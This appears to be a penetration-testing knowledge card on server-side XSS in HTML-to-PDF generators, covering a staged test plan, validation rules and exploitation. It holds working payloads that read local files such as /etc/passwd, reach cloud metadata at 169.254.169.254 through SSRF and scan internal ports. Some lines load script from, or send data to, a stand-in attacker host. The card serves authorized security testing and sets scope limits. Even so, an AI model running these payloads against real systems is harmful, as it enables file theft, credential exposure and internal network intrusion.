# Server-Side XSS via Dynamic PDF Generation

`pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.md)

> When a backend renders user-controlled input into a PDF via an HTML engine, injected HTML/JS executes in the server-side renderer, escalating to local file read and SSRF (incl. cloud metadata).

## Fire when you see (fingerprints)
- feature that generates a PDF from user input (invoices, reports, tickets, certificates, resumes)
- User-controlled fields (name/address/comment) later appearing inside a downloadable PDF
- engine banners/artifacts: wkhtmltopdf (WebKit), TCPDF, FPDF (PHP), PDFKit (Node), iText (Java), PhantomJS, PD4ML
- PDF metadata/Producer string naming an HTML-to-PDF converter
- server-side headless browser fetching URLs placed in input


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a feature that renders user input into a PDF (invoice/report/ticket/certificate/resume) where a user field (name/address/comment) reaches the PDF, and read the PDF metadata/Producer for an HTML-to-PDF engine banner (wkhtmltopdf/TCPDF/FPDF/PDFKit/iText/PhantomJS/PD4ML) · *expect:* your input appears in the rendered PDF, or a known engine is named · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] controlled account; proxy on; Burp Collaborator/OAST armed for blind; save a clean baseline PDF from benign input.

**P1 · Surface mapping**
- [P1.1] list each PDF-generating feature + the exact user field(s) that reach the renderer. One line per feature.
- [P1.2] per feature note visible (PDF returned to you → read output directly) vs blind (not returned → exfil via OOB), and the engine from Producer/metadata → picks the payload family (script vs img/svg; PD4ML attachment; annotation).

**P2 · Detection probes**
- [P2.1] *trigger:* PDF visible · *do:* inject `<img src=x onerror=document.write('test')>` (see Payloads › Discovery) · *expect:* `test` rendered into the PDF = HTML is interpreted · *→* pass: P3 · fail: P2.2.
- [P2.2] *trigger:* `<script>` may be stripped/inert · *do:* `<script>document.write(JSON.stringify(window.location))</script>`, else fall back to `<svg><script><![CDATA[…]]>` or SVG `foreignObject` (see Payloads) · *expect:* JS executes (location written) · *→* pass: P3 · fail: P2.3.
- [P2.3] *trigger:* PDF not returned (blind) · *do:* `<img src=http://<oast>/>` or `new Image().src=…` (see Payloads) · *expect:* an inbound hit at OAST from the server IP · *→* pass: P3 · fail: P2.4.
- [P2.4] *trigger:* need render context/path · *do:* path-disclosure `<script>document.write(window.location)</script>` · *expect:* the `file://` path or URL the bot renders · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* baseline benign field vs one field carrying the working exec payload from P2, tagged with a unique token · *expect:* the attacker-controlled DOM/JS artifact (or OAST callback on that unique token) present only in the modified PDF · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *trigger:* JS exec confirmed · *do:* local file read via XHR to `file:///etc/passwd` → `document.write(btoa(responseText))` (see Payloads) · *expect:* base64 of a system file in the PDF/OAST · *→* pass: P4.2. *floor:* read `/etc/passwd`, not user data; if a file holds third-party PII, one redacted line proves it, STOP.
- [P4.2] *trigger:* `<script>` blocked but embed tags allowed · *do:* `<iframe|object|embed|portal src=file:///etc/passwd>` / `<link rel=attachment href=file:///…>` / `<meta refresh url=file://…>` (see Payloads) · *expect:* file contents embedded in the PDF · *→* pass: P4.3.
- [P4.3] *trigger:* PD4ML or annotation engine · *do:* `<pd4ml:attachment src=/etc/passwd>` or `<annotation file=/etc/passwd>` (see Payloads) · *expect:* the local file attached into the PDF · *→* pass: P5. *floor:* benign file only.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* `file://` read works · *do:* swap to `http://169.254.169.254/latest/meta-data/` (and `/user-data`) via iframe/SVG foreignObject (see Payloads); if filtered, apply Related `url-format-bypass.md` · *expect:* cloud metadata/credentials in output = SSRF (Related `ssrf/`) · *→* ceiling. *floor:* read ONE metadata path to prove; do not harvest or replay cloud creds.
- [P5.2] *trigger:* internal-host/timeout recon wanted · *do:* bounded probe — `fetch(http://localhost:PORT,{mode:no-cors})` over a SHORT port list pinging OAST on open, and/or the bot-delay timing probe (see Payloads) · *expect:* which ports answer / the render timeout budget · *floor:* DoS-adjacent — a handful of ports at low rate, STOP at the trend; NO 0–1000 sweep against a real target.
- [P5.3] *trigger:* PD4ML + mixed-priv host (e.g. mpm-itk `AssignUserId root`) · *do:* confirm each hop independently: low-priv writer → higher-priv renderer → PDF readable by writer → disclosed-key validity · *expect:* the full chain proven before claiming privesc/key login · *floor:* a DB row or loopback listener alone is NOT proof.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline PDF + modified PDF + the single changed field + raw req/resp + OAST logs + screenshot/HAR; for file read include the base64→decoded file. Run the 8-gate. Severity = demonstrated ceiling (reflected PDF-XSS < local file read < SSRF-to-metadata-creds); privesc only if every hop is confirmed.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control with the evidence path to this card's `## Live results` and engagement memory (refutations are first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context render of the PDF from one changed field shows a benign marker the injected HTML/JS **executed** inside the server-side renderer — not that the payload text appears. Visible PDF: `document.write` emits a unique sentinel into the output. Blind PDF: a unique-token OOB callback (DNS/HTTP) arrives **from the renderer's egress IP**. File-read rung: a benign sentinel / known-harmless file (`/etc/hostname` or an operator-planted marker) returned verbatim and consistent across embed vectors. SSRF rung: unique-token OOB callback from the egress IP, or ONE cloud-metadata path returned.
- **Success shapes:** `<script>document.write(marker)</script>` runs (script-capable engine); `<script>` inert → `<img onerror=document.write(marker)>` / SVG `<script><![CDATA[…]]>` / SVG `foreignObject` fires; blind-only engines → resource-load OOB (`<img src=OAST>`, `new Image().src`, `<link>`, `<iframe>`, `<meta refresh>`, `<base>`); file embed → `<iframe|object|embed|portal src=file://>`, `<link rel=attachment>`, `<meta refresh url=file://>`; PD4ML → `<pd4ml:attachment src=…>`; annotation engines → `<annotation file=…>`. A marker failing in one engine/sink is **not** a negative for the others.
- **Benign proof (floor):** one sentinel echoed into the PDF, or one OOB token from the egress IP, or one `/etc/hostname`-class read; for SSRF read ONE metadata path to prove reach — never harvest or replay cloud creds; stop at first proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: reflected PDF-XSS (engine/interaction-gated) = Medium; server-side local file read = High; SSRF returning cloud-metadata / internal-admin privileged data = Critical (PD4ML/mpm-itk privesc only if every hop is independently confirmed).
- **Fallback:** clean deterministic oracle (marker execution in the PDF / unique-token OOB / verbatim sentinel file).

**Dedup:** per-input · key = each PDF-generating feature × the user field that reaches the renderer (each injection point needs its own output-encoding fix); a proven file-read→SSRF reach is recorded as reach-available, not a new per-field finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject <img src=x onerror=document.write('test')> or <script>document.write(JSON.stringify(window.location))</script> and check PDF output
- Blind: inject <img src=http://attacker/> / new Image().src=... and watch for an inbound request from the server
- Path disclosure: <script>document.write(window.location)</script> reveals the file:// path or URL the bot renders
- <script> tags may not run — fall back to <img onerror>, <svg><script><![CDATA[ ]]>, SVG foreignObject


## Exploitation
- Local file read via XHR: x=new XMLHttpRequest; x.open('GET','file:///etc/passwd'); x.onload=document.write(btoa(this.responseText))
- File read via embedding tags: <iframe src=file:///etc/passwd>, <object data=file:///etc/passwd>, <embed>, <portal>, <link rel=attachment href=file:///root/secret.txt>, <meta http-equiv=refresh url=file:///etc/passwd>
- SSRF: swap file:// for http://169.254.169.254/latest/meta-data/ (or user-data) to hit cloud metadata
- Load remote attacker-controlled script so payload can be iterated server-side: <script src=http://attacker/myscripts.js>
- SVG foreignObject with nested iframes to Collaborator and metadata endpoint
- PD4ML attachment abuse: <pd4ml:attachment src=/etc/passwd> attaches a local file into the PDF for retrieval
- <annotation file=/etc/passwd ...> for annotation-based file embed


## Escalation
- XSS-in-renderer -> local file read (/etc/passwd, SSH keys, app source/config)
- local file read -> SSRF -> cloud metadata / internal services
- Port scan internal host: fetch(http://localhost:PORT,{mode:no-cors}) loop pinging attacker on open ports
- Bot-delay timing probe (setInterval pinging attacker every 500ms) to learn render timeout budget for slow payloads
- Local privesc path (PD4ML/mpm-itk): low-priv writer -> HTML rendered by higher-priv service (Apache AssignUserId root) -> PDF readable by writer -> disclosed SSH key login — each hop must be independently confirmed


## Bypasses
- Use <img onerror> / SVG when <script> is stripped or not executed by the engine
- Blind exfil via resource loads (Image/link/iframe) when PDF output is not visible to attacker
- url-format-bypass page for SSRF filter evasion when target IP/domain is blocked


## Payloads
```
<img src="x" onerror="document.write('<iframe src=file:///etc/passwd></iframe>')"/>
<script>x=new XMLHttpRequest;x.onload=function(){document.write(btoa(this.responseText))};x.open("GET","file:///etc/passwd");x.send();</script>
<iframe src="http://169.254.169.254/latest/meta-data/" width=800 height=500></iframe>
<script src="http://attacker.com/myscripts.js"></script>
<pd4ml:attachment src="/etc/passwd" description="attachment sample" icon="Paperclip" />
<svg xmlns:xlink=.. ><foreignObject><body xmlns=http://www.w3.org/1999/xhtml><iframe src=http://169.254.169.254/latest/meta-data/></iframe></body></foreignObject></svg>
<base href="http://attacker.com" />  ·  <meta http-equiv="refresh" content="0;url=file:///etc/passwd">
```


## Tools
- wkhtmltopdf / TCPDF / FPDF / PDFKit / iText / PhantomJS / PD4ML (target engines)
- Burp Collaborator (blind OOB confirmation)
- allanlw/svg-cheatsheet (SVG payload collection)


## Notes
- In normal exploitation the generated PDF is downloadable, so document.write output is directly visible; if not, treat it as blind and exfil via web requests
- A DB row or loopback listener alone does NOT prove the privesc flow — establish the full writer->renderer->readable-PDF chain before claiming file disclosure


## Related
- ssrf-server-side-request-forgery/
- ssrf-server-side-request-forgery/url-format-bypass.md
- cloud metadata 169.254.169.254

